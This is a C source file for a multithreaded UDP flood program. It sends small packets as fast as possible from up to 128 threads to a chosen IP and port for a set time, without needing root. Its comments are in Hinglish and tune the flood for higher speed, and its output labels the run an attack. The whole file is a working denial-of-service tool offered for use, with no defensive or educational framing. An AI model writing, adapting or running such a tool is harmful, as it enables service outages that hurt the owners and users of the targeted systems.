#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <time.h>

#define SMALL_PAYLOAD_SIZE 32    // Bahut chhota payload (tum 0 bhi rakh sakte ho)
#define MAX_THREADS 128          // Zyada threads allowed (adjust kar sakte ho)

struct thread_data {
    char ip[32];
    int port;
    int duration;
};

void *flood(void *arg) {
    struct thread_data *data = (struct thread_data *)arg;
    struct sockaddr_in target;
    int sock;
    time_t endtime;
    char small_payload[SMALL_PAYLOAD_SIZE];

    // Simple random-ish garbage (ya memset 0 kar do)
    memset(small_payload, 0xAA, SMALL_PAYLOAD_SIZE);   // Change kar sakte ho

    sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) {
        perror("UDP socket creation failed");
        return NULL;
    }

    // Optional: Send buffer bada karo for higher speed (non-root bhi kaam karta hai)
    int sndbuf = 4 * 1024 * 1024;  // 4MB
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    memset(&target, 0, sizeof(target));
    target.sin_family = AF_INET;
    target.sin_port = htons(data->port);
    inet_pton(AF_INET, data->ip, &target.sin_addr);

    endtime = time(NULL) + data->duration;

    while (time(NULL) < endtime) {
        sendto(sock, small_payload, SMALL_PAYLOAD_SIZE, 0,
               (struct sockaddr *)&target, sizeof(target));
        // No sleep → maximum speed
    }

    close(sock);
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc != 5) {
        printf("Usage: ./pay <IP> <PORT> <TIME_seconds> <THREADS>\n");
        printf("Example: ./pay 192.168.1.100 12345 30 64\n");
        printf("Note: No sudo needed now!\n");
        return 1;
    }

    char *ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int threads = atoi(argv[4]);

    if (threads > MAX_THREADS) threads = MAX_THREADS;

    printf("[+] High Speed Small UDP Flood Started (Many small packets)\n");
    printf("Target     : %s:%d\n", ip, port);
    printf("Duration   : %d seconds\n", duration);
    printf("Threads    : %d\n", threads);
    printf("Payload    : %d bytes (small)\n", SMALL_PAYLOAD_SIZE);
    printf("Mode       : Normal UDP socket (no root required)\n\n");

    pthread_t thread_ids[MAX_THREADS];
    struct thread_data tdata[MAX_THREADS];

    for (int i = 0; i < threads; i++) {
        strncpy(tdata[i].ip, ip, 31);
        tdata[i].port = port;
        tdata[i].duration = duration;

        if (pthread_create(&thread_ids[i], NULL, flood, &tdata[i]) != 0) {
            perror("Thread creation failed");
        }
    }

    for (int i = 0; i < threads; i++) {
        pthread_join(thread_ids[i], NULL);
    }

    printf("[+] Attack Finished\n");
    return 0;
}
